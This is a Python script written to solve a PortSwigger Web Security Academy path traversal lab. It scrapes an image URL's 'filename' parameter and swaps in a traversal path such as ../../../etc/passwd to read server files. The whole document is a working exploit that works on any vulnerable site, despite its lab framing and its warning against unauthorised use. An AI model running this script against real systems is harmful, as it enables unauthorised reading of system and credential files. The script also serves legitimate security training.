"""This script will test a simple path traversal vulnerability in a web application. It was written to pass the lab at https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice/path-traversal-apprentice/file-path-traversal/lab-simple# The script will send a GET request to the target URL, source the image url, build the target query payload, send a second request with said payload and print the response.

Usage: python wsa_simple_path_traversal_lab.py <url> [-t TIMEOUT] [-p PREVIEW] [-ta TARGET PATH (../../../etc/passwd)]

DO NOT POINT THIS SCRIPT AT A LIVE TARGET WITHOUT PERMISSION."""

import requests as req
import sys
import argparse
from bs4 import BeautifulSoup as bs
import urllib

def validate_preview(preview: str) -> int:
    """
    Check the range of the preview argument.
    """
    try:
        value = int(preview)
    except ValueError:
        raise argparse.ArgumentTypeError(f"Preview must be an integer, got '{preview}'")
    if not (20 <= value <= 2000):
        raise argparse.ArgumentTypeError(f"Preview must be between 20 and 2000, got '{preview}'")
    return value

def validate_timeout(timeout: str) -> float:
    """
    Check the range of the timeout argument.
    """
    try:
        value = float(timeout)
    except ValueError:
        raise argparse.ArgumentTypeError(f"Timeout must be a float or int, got '{timeout}'")
    if not (1.0 <= value <= 300.0):
        raise argparse.ArgumentTypeError(f"Timeout must be between 1.0 and 300.0, got '{timeout}'")
    return value

def parse_arguments() -> argparse.Namespace:
    """
    Parse command line arguments.

    Returns:
        argparse.Namespace: Parsed command line arguments.
    """
    parser = argparse.ArgumentParser(description='HTTP Inspector Tool')
    parser.add_argument(
        'url',
        help='The URL to inspect')
    parser.add_argument(
        '-t',
        '--timeout',
        type=validate_timeout,
        default=10.0,
        help='Timeout for the request in seconds (1.0 to 300.0)')
    parser.add_argument(
        '-p',
        '--preview',
        type=validate_preview,
        default=500,
        help='Maximum size of response body to display (20 to 2000)')
    parser.add_argument(
        '-ta',
        '--target',
        type=str,
        default='',
        help='Target path for traversal testing (e.g., /etc/passwd or ../../../../etc/passwd)'
    )

    return parser.parse_args()

def resolve_img_path(target: str, response: req.Response) -> str:
    """
    Resolve the path of the URL based on the response.

    Args:
        target (str): The target path for traversal testing.
        response (req.Response): The HTTP response object.

    Returns:
        str: The resolved path.
    """
    soup = bs(response.text, 'html.parser')
    t = ''
    # print(soup.select('img[src]'))
    for img in soup.select('img[src]'):
        # print(urllib.parse.urlsplit(img['src']))
        params = urllib.parse.parse_qs(urllib.parse.urlsplit(img['src']).query)
        base_url = urllib.parse.urljoin(response.url, img['src'])
        if 'filename' in params:
            if not t:
                p = base_url.split(params["filename"][0])
                t = p[0] + target
    return t

def fetch_response(url: str, timeout: float) -> req.Response:
    return req.get(url, timeout=timeout)

def display_response(response: req.Response, preview: int) -> None:
    content_type = response.headers.get('content-type','unknown')
    s = response.status_code
    size = len(response.content)
    print(f"Content-Type: {content_type}")
    print(f"Status Code: {s}")
    print(f"Response Body Size: {size}")
    if content_type.startswith('text/'):
        print(response.text[:preview])
    if content_type.startswith('image/'):
        print(response.content[:preview])

def main() -> None:
    args = parse_arguments()

    print("Portswigger Web Security Academy - Simple Path Traversal Lab Solver")
    print("===================")
    try:
        r = fetch_response(args.url, args.timeout)
        display_response(r, args.preview)
        r2 = fetch_response(resolve_img_path(args.target, r), args.timeout)
        display_response(r2, args.preview)
    except req.exceptions.RequestException as e:
        print(f"Error fetching the URL: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()